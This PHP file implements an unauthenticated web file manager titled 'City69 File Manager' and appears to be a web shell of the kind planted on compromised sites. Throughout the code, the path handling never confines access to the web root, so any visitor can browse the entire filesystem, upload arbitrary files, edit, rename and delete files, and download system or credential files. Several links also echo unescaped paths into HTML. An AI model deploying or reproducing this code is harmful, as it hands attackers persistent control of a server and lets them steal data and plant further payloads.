<?php
error_reporting(E_ALL);
session_start();

$SCRIPT_DIR = rtrim(realpath(dirname(__FILE__)), '/');

$ROOT = rtrim(realpath($_SERVER['DOCUMENT_ROOT']), '/');

function safe_path($path)
{
    $real = realpath($path);

    if ($real === false) {
        return false;
    }
    
    return $real;
}

if (!function_exists('file_put_contents')) {
    function file_put_contents($filename, $data) {
        $fp = @fopen($filename, 'w');
        if (!$fp) return false;
        $bytes = fwrite($fp, $data);
        fclose($fp);
        return $bytes;
    }
}

if (!function_exists('scandir')) {
    function scandir($dir) {
        $dh = @opendir($dir);
        if (!$dh) return false;
        $files = array();
        while (($file = readdir($dh)) !== false) {
            $files[] = $file;
        }
        closedir($dh);
        sort($files);
        return $files;
    }
}

$requested_dir = isset($_GET['dir']) ? $_GET['dir'] : $SCRIPT_DIR;

$current = safe_path($requested_dir);
$path_error = false;
$error_message = '';

if (!$current) {
    if (isset($_SESSION['last_valid_dir'])) {
        $current = $_SESSION['last_valid_dir'];
    } else {
        $current = $SCRIPT_DIR;
    }
    $path_error = true;
    $error_message = "Cannot Access Directory: " . htmlspecialchars($requested_dir);
} else {
    $_SESSION['last_valid_dir'] = $current;
}

$msg = '';

if (isset($_POST['upload'])) {
    if (!empty($_FILES['file']['name'])) {
        $dest = $current . '/' . basename($_FILES['file']['name']);
        if (move_uploaded_file($_FILES['file']['tmp_name'], $dest)) {
            $msg = "File uploaded";
        } else {
            $msg = "Upload failed";
        }
    }
}

if (isset($_POST['new_file'])) {
    $name = trim($_POST['filename']);

    if ($name !== '') {
        $dest = $current . '/' . $name;
        if (file_put_contents($dest, '') !== false) {
            $msg = "File created";
        } else {
            $msg = "Failed to create file";
        }
    }
}

if (isset($_POST['new_folder'])) {
    $name = trim($_POST['foldername']);

    if ($name !== '') {
        $dest = $current . '/' . $name;
        if (mkdir($dest)) {
            $msg = "Folder created";
        } else {
            $msg = "Failed to create folder";
        }
    }
}

if (isset($_GET['delete'])) {

    $target = safe_path($_GET['delete']);

    if ($target) {

        if (is_file($target)) {
            if (unlink($target)) {
                $msg = "File deleted";
            } else {
                $msg = "Failed to delete file";
            }
        }

        if (is_dir($target)) {
            if (@rmdir($target)) {
                $msg = "Folder deleted";
            } else {
                $msg = "Failed to delete folder (folder must be empty)";
            }
        }
    }
}

if (isset($_POST['delete_multiple'])) {
    if (isset($_POST['selected_items']) && is_array($_POST['selected_items'])) {
        $deleted_count = 0;
        $failed_count = 0;
        $failed_items = array();
        
        foreach ($_POST['selected_items'] as $item) {
            $target = safe_path($item);
            
            if ($target) {
                if (is_file($target)) {
                    if (unlink($target)) {
                        $deleted_count++;
                    } else {
                        $failed_count++;
                        $failed_items[] = basename($target);
                    }
                } elseif (is_dir($target)) {
                    if (@rmdir($target)) {
                        $deleted_count++;
                    } else {
                        $failed_count++;
                        $failed_items[] = basename($target) . ' (folder not empty)';
                    }
                }
            }
        }
        
        if ($deleted_count > 0 && $failed_count == 0) {
            $msg = "Successfully deleted " . $deleted_count . " item(s)";
        } elseif ($deleted_count > 0 && $failed_count > 0) {
            $msg = "Deleted " . $deleted_count . " item(s). Failed to delete: " . implode(', ', $failed_items);
        } elseif ($failed_count > 0) {
            $msg = "Failed to delete: " . implode(', ', $failed_items);
        } else {
            $msg = "No items selected for deletion";
        }
    } else {
        $msg = "No items selected for deletion";
    }
}

if (isset($_POST['rename'])) {

    $old = safe_path($_POST['old']);

    if ($old) {

        $new = dirname($old) . '/' . basename($_POST['new']);

        if (rename($old, $new)) {
            $msg = "Renamed";
        } else {
            $msg = "Rename failed";
        }
    }
}

if (isset($_POST['save_file'])) {

    $file = safe_path($_POST['file']);

    if ($file && is_file($file)) {

        if (file_put_contents($file, $_POST['content']) !== false) {
            $_SESSION['save_msg'] = "File saved successfully";
        } else {
            $_SESSION['save_msg'] = "Failed to save file";
        }
    }
    
    $redirect_dir = dirname($file);
    header("Location: ?dir=" . $redirect_dir);
    exit;
}

if (isset($_GET['download'])) {

    $file = safe_path($_GET['download']);

    if ($file && is_file($file)) {

        header('Content-Type: application/octet-stream');
        header(
            'Content-Disposition: attachment; filename="' .
            basename($file) .
            '"'
        );

        readfile($file);
        exit;
    }
}

if (isset($_SESSION['save_msg'])) {
    $msg = $_SESSION['save_msg'];
    unset($_SESSION['save_msg']);
}

if (isset($_GET['edit'])) {

    $file = safe_path($_GET['edit']);

    if ($file && is_file($file)) {

        $content = htmlspecialchars(
            file_get_contents($file)
        );

        ?>
        <!doctype html>
        <html>
        <head>
            <meta charset="utf-8">
            <title>Edit File</title>
            <style>
                body{
                    font-family: Arial, sans-serif;
                    margin: 20px;
                    background-color: #0a0e12;
                    color: #e4e6eb;
                }
                h2 {
                    color: #e4e6eb;
                }
                textarea {
                    width: 100%;
                    height: 500px;
                    background-color: #1a202c;
                    color: #e4e6eb;
                    border: 1px solid #2d3748;
                    padding: 10px;
                    font-family: monospace;
                }
                button {
                    background-color: #4a5568;
                    color: #e4e6eb;
                    border: 1px solid #4a5568;
                    padding: 8px 12px;
                    border-radius: 4px;
                    cursor: pointer;
                }
                button:hover {
                    background-color: #63b3ed;
                    color: #0a0e12;
                }
                .cancel {
                    background-color: #2d3748;
                    margin-left: 10px;
                }
                .cancel:hover {
                    background-color: #fc8181;
                }
                .save-btn {
                    background-color: #48bb78;
                }
                .save-btn:hover {
                    background-color: #68d391;
                }
            </style>
        </head>
        <body>
            <h2>Edit File: <?php echo htmlspecialchars(basename($file)); ?></h2>
            
            <form method="post">
                <input type="hidden" name="file" value="<?php echo htmlspecialchars($file); ?>">
                <textarea name="content"><?php echo $content; ?></textarea>
                <br><br>
                <button name="save_file" class="save-btn">Save</button>
                <a href="?dir=<?php echo dirname($file); ?>" style="text-decoration: none;">
                    <button type="button" class="cancel">Cancel</button>
                </a>
            </form>
        </body>
        </html>
        <?php
        exit;
    }
}

$sortedItems = array();
$directories = array();
$files = array();

if (!$path_error && $current) {
    $items = @scandir($current);
    
    if ($items === false) {
        $path_error = true;
        $error_message = "Cannot Access Directory: " . htmlspecialchars($current);
    } else {
        foreach ($items as $item) {
            if ($item === '.' || $item === '..') {
                continue;
            }
            
            $itemPath = $current . '/' . $item;
            
            if (is_dir($itemPath)) {
                $directories[] = $item;
            } else {
                $files[] = $item;
            }
        }
        
        sort($directories);
        sort($files);
        $sortedItems = array_merge($directories, $files);
    }
}

$path = $current;
$path = str_replace("\\", "/", $path);
$paths = explode("/", $path);

$filtered_paths = array();
foreach ($paths as $p) {
    if ($p !== '') {
        $filtered_paths[] = $p;
    }
}
$paths = $filtered_paths;

?>
<!doctype html>
<html>
<head>
<meta charset="utf-8">
<title>City69 File Manager</title>

<style>

body{
    font-family: Arial, sans-serif;
    margin: 20px;
    background-color: #0a0e12;
    color: #e4e6eb;
}

h2 {
    color: #e4e6eb;
    margin-top: 0;
    margin-bottom: 20px;
}

h3 {
    color: #e4e6eb;
}

table{
    width: 100%;
    border-collapse: collapse;
    background-color: #1a202c;
}

td, th{
    border: 1px solid #2d3748;
    padding: 10px;
}

th {
    background-color: #2d3748;
    text-align: left;
    color: #e4e6eb;
}

tr:hover {
    background-color: #2d3748;
}

a{
    color: #63b3ed;
    text-decoration: none;
}

a:hover {
    text-decoration: underline;
}

button, input[type="text"], input[type="file"] {
    background-color: #2d3748;
    color: #e4e6eb;
    border: 1px solid #4a5568;
    padding: 8px 12px;
    border-radius: 4px;
}

button {
    cursor: pointer;
    background-color: #4a5568;
}

button:hover {
    background-color: #63b3ed;
    color: #0a0e12;
}

.action-bar {
    display: flex;
    gap: 20px;
    flex-wrap: wrap;
    align-items: flex-end;
    margin-bottom: 25px;
    padding: 15px 0;
    border-bottom: 1px solid #2d3748;
}

.action-group {
    display: flex;
    align-items: center;
    gap: 8px;
}

.breadcrumb {
    background-color: #1a202c;
    padding: 12px 15px;
    border-radius: 6px;
    margin: 15px 0;
    font-family: monospace;
    font-size: 14px;
    border-left: 3px solid #63b3ed;
    word-break: break-all;
    border: 1px solid #2d3748;
}

.breadcrumb a {
    color: #63b3ed;
    text-decoration: none;
    margin-right: 5px;
}

.breadcrumb a:hover {
    color: #f1c40f;
}

.breadcrumb strong {
    color: #e4e6eb;
}

.home-link {
    display: inline-block;
    margin: 10px 0;
    padding: 5px 15px;
    background-color: #2d3748;
    border-radius: 4px;
    border: 1px solid #4a5568;
}

.home-link:hover {
    background-color: #4a5568;
    text-decoration: none;
}

.folder-link a {
    color: #fbbf24;
    font-weight: bold;
}

.folder-link a:hover {
    color: #fcd34d;
}

.delete-link {
    color: #fc8181;
}

.delete-link:hover {
    color: #feb2b2;
}

.msg-success {
    background-color: #22543d;
    color: #9ae6b4;
    padding: 10px;
    border-radius: 4px;
    margin-bottom: 15px;
    border-left: 3px solid #48bb78;
    border: 1px solid #2f855a;
}

.error-message {
    background-color: #742a2a;
    color: #fc8181;
    padding: 15px;
    border-radius: 4px;
    margin: 15px 0;
    border-left: 3px solid #fc8181;
    text-align: center;
    font-weight: bold;
    border: 1px solid #9b2c2c;
}

.empty-message {
    text-align: center;
    padding: 40px;
    color: #718096;
}

.checkbox-column {
    width: 30px;
    text-align: center;
}

input[type="checkbox"] {
    width: 16px;
    height: 16px;
    cursor: pointer;
    accent-color: #63b3ed;
}

.delete-multiple-btn {
    background-color: #9b2c2c !important;
    border-color: #9b2c2c !important;
}

.delete-multiple-btn:hover {
    background-color: #fc8181 !important;
    color: #0a0e12 !important;
}

.select-all-label {
    cursor: pointer;
}

.toolbar {
    display: flex;
    gap: 15px;
    align-items: center;
    margin-bottom: 15px;
    padding: 10px;
    background-color: #1a202c;
    border-radius: 6px;
    border: 1px solid #2d3748;
}

.toolbar span {
    color: #718096;
    font-size: 14px;
}

::placeholder {
    color: #718096;
}

::-webkit-scrollbar {
    width: 8px;
    height: 8px;
}
::-webkit-scrollbar-track {
    background: #1a202c;
}
::-webkit-scrollbar-thumb {
    background: #4a5568;
    border-radius: 4px;
}
::-webkit-scrollbar-thumb:hover {
    background: #63b3ed;
}
</style>

<script>
function toggleAllCheckboxes(source) {
    var checkboxes = document.getElementsByName('selected_items[]');
    for (var i = 0; i < checkboxes.length; i++) {
        checkboxes[i].checked = source.checked;
    }
    updateSelectedCount();
}

function updateSelectedCount() {
    var checkboxes = document.getElementsByName('selected_items[]');
    var checkedCount = 0;
    for (var i = 0; i < checkboxes.length; i++) {
        if (checkboxes[i].checked) {
            checkedCount++;
        }
    }
    var countSpan = document.getElementById('selectedCount');
    if (countSpan) {
        countSpan.innerHTML = checkedCount;
    }
    var deleteBtn = document.getElementById('deleteMultipleBtn');
    if (deleteBtn) {
        deleteBtn.disabled = (checkedCount === 0);
    }
}

function confirmDeleteMultiple() {
    var checkboxes = document.getElementsByName('selected_items[]');
    var checkedCount = 0;
    for (var i = 0; i < checkboxes.length; i++) {
        if (checkboxes[i].checked) {
            checkedCount++;
        }
    }
    if (checkedCount === 0) {
        alert('Please select at least one item to delete.');
        return false;
    }
    return confirm('Are you sure you want to delete ' + checkedCount + ' selected item(s)?\n\nNote: Folders must be empty to be deleted.');
}
</script>

</head>
<body>

<h2>City69 File Manager</h2>

<?php if($msg): ?>
<div class="msg-success"><?php echo htmlspecialchars($msg); ?></div>
<?php endif; ?>

<?php if($path_error): ?>
<div class="error-message">
    <?php echo $error_message; ?>
</div>
<?php endif; ?>

<div class="action-bar">
    <form method="post" enctype="multipart/form-data" class="action-group">
        <input type="file" name="file">
        <button name="upload">Upload File</button>
    </form>

    <form method="post" class="action-group">
        <input type="text" name="foldername" placeholder="folder name" size="15">
        <button name="new_folder">Create Folder</button>
    </form>

    <form method="post" class="action-group">
        <input type="text" name="filename" placeholder="file name" size="15">
        <button name="new_file">Create File</button>
    </form>
</div>

<div>
    <a href="?dir=<?php echo $SCRIPT_DIR; ?>" class="home-link">Home</a>
</div>

<div class="breadcrumb">
    <strong>Current Directory:</strong><br>
    <a href="?dir=/">/</a>
    <?php
    $fullPath = '';
    foreach($paths as $index => $pat){
        if(empty($pat)) continue;
        $fullPath .= '/' . $pat;
        echo '<a href="?dir=' . $fullPath . '">' . htmlspecialchars($pat) . '</a>/';
    }
    ?>
</div>

<br>

<?php if(!$path_error && !empty($sortedItems)): ?>
<div class="toolbar">
    <form method="post" onsubmit="return confirmDeleteMultiple();" style="display: flex; gap: 15px; align-items: center; flex-wrap: wrap;">
        <span>Selected: <span id="selectedCount">0</span> item(s)</span>
        <button type="submit" name="delete_multiple" id="deleteMultipleBtn" class="delete-multiple-btn" disabled>
            Delete Selected
        </button>
    </form>
</div>
<?php endif; ?>

<h3>Directory Contents</h3>

<?php if($path_error): ?>
<?php elseif(empty($sortedItems)): ?>
    <div class="empty-message">Directory is empty</div>
<?php else: ?>

<form method="post" onsubmit="return confirmDeleteMultiple();" id="deleteForm">
<table>
    <thead>
        <tr>
            <th class="checkbox-column">
                <input type="checkbox" onclick="toggleAllCheckboxes(this)" title="Select All / Deselect All">
            </th>
            <th>Name</th>
            <th>Type</th>
            <th>Size</th>
            <th>Actions</th>
        </tr>
    </thead>
    <tbody>

<?php
foreach ($sortedItems as $item) {

    $itemPath = $current . '/' . $item;
    $isDir = is_dir($itemPath);

    echo '<tr>';
    
    echo '<td class="checkbox-column">';
    echo '<input type="checkbox" name="selected_items[]" value="' . htmlspecialchars($itemPath) . '" onclick="updateSelectedCount()">';
    echo '</td>';

    if ($isDir) {
        echo '<td class="folder-link">
                <a href="?dir=' . $itemPath . '">' . htmlspecialchars($item) . '</a>
                </td>';
        echo '<td>Directory</td>';
        echo '<td>-</td>';
    } else {
        echo '<td>' . htmlspecialchars($item) . '</td>';
        echo '<td>File</td>';
        echo '<td>' . number_format(filesize($itemPath)) . ' bytes</td>';
    }

    echo '<td>';

    if (!$isDir) {
        echo '<a href="?edit=' . $itemPath . '">Edit</a> ';
        echo '<a href="?download=' . $itemPath . '">Download</a> ';
    }

    ?>
    <form method="post" style="display:inline;">
        <input type="hidden" name="old" value="<?php echo htmlspecialchars($itemPath); ?>">
        <input type="text" name="new" placeholder="new name" size="10" style="padding: 4px 6px;">
        <button name="rename" style="padding: 4px 6px;">Rename</button>
    </form>
    <?php

    echo '<a href="?dir=' . $current . '&delete=' . $itemPath . '" 
          onclick="return confirm(\'Delete ' . htmlspecialchars($item) . '?\')" class="delete-link">Delete</a>';

    echo '</td>';
    echo '</tr>';
}
?>

    </tbody>
</table>

<div style="margin-top: 15px; text-align: right;">
    <button type="submit" name="delete_multiple" class="delete-multiple-btn" onclick="return confirmDeleteMultiple();">
        Delete Selected Items
    </button>
</div>

</form>

<?php endif; ?>

</body>
</html>
